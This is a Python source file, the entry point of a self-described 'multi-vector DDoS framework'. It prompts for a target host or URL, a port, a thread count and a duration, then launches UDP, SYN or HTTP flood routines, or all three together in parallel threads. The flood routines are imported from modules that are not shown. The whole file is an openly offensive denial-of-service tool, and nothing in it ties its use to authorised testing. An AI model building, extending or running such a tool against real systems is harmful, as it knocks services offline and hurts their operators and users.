#!/usr/bin/env python3
"""HUSSAINE VIP — multi-vector DDoS framework."""

import sys
import threading

from core import udp_flood, syn_flood, http_flood
from utils import banner


def _resolve_host(target):
    """Turn a URL or host into a bare IP/hostname."""
    if "://" in target:
        import urllib.parse
        return urllib.parse.urlsplit(target).hostname
    return target.split("/")[0].split(":")[0]


def run_udp():
    host = banner.ask("Target IP/host")
    port = banner.ask("Port", int, 80)
    threads = banner.ask("Threads", int, 500)
    duration = banner.ask("Duration seconds (blank = infinite)", int, 60)
    if banner.confirm(f"Launch UDP flood on {host}:{port} with {threads} threads?"):
        udp_flood.launch(host, port, threads, duration)


def run_syn():
    host = banner.ask("Target IP/host")
    port = banner.ask("Port", int, 80)
    threads = banner.ask("Threads", int, 300)
    duration = banner.ask("Duration seconds (blank = infinite)", int, 60)
    if banner.confirm(f"Launch SYN flood on {host}:{port} with {threads} threads?"):
        syn_flood.launch(host, port, threads, duration)


def run_http():
    url = banner.ask("Target URL (e.g. https://site.com/)")
    threads = banner.ask("Threads", int, 800)
    duration = banner.ask("Duration seconds (blank = infinite)", int, 90)
    if banner.confirm(f"Launch HTTP flood on {url} with {threads} threads?"):
        http_flood.launch(url, threads, duration)


def run_multi():
    target = banner.ask("Target (IP or URL)")
    port = banner.ask("UDP/SYN port", int, 80)
    threads = banner.ask("Threads per vector", int, 250)
    duration = banner.ask("Duration seconds", int, 90)
    host = _resolve_host(target)
    url = target if "://" in target else f"http://{target}"

    if not banner.confirm(
        f"Multi-vector on {host} — UDP:{port}, SYN:{port}, HTTP:{url}, "
        f"{threads}x3 threads?"
    ):
        return

    jobs = [
        threading.Thread(target=udp_flood.launch,
                         args=(host, port, threads, duration, "UDP")),
        threading.Thread(target=syn_flood.launch,
                         args=(host, port, threads, duration, "SYN")),
        threading.Thread(target=http_flood.launch,
                         args=(url, threads, duration, "HTTP")),
    ]
    for j in jobs:
        j.start()
    for j in jobs:
        j.join()
    print("\n[+] Multi-vector attack complete.\n")


def main():
    while True:
        banner.show_banner()
        banner.menu()
        choice = banner.ask("Select vector", str, "0")

        if choice == "1":
            run_udp()
        elif choice == "2":
            run_syn()
        elif choice == "3":
            run_http()
        elif choice == "4":
            run_multi()
        elif choice == "0":
            print(f"\n{banner.GREEN}  Goodbye, Hussaine. 👑{banner.RESET}\n")
            sys.exit(0)
        else:
            print(f"{banner.RED}  Invalid choice.{banner.RESET}")

        input(f"\n{banner.YELLOW}  Press ENTER to return to menu...{banner.RESET}")


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n{banner.RED}  Interrupted.{banner.RESET}")
        sys.exit(1)
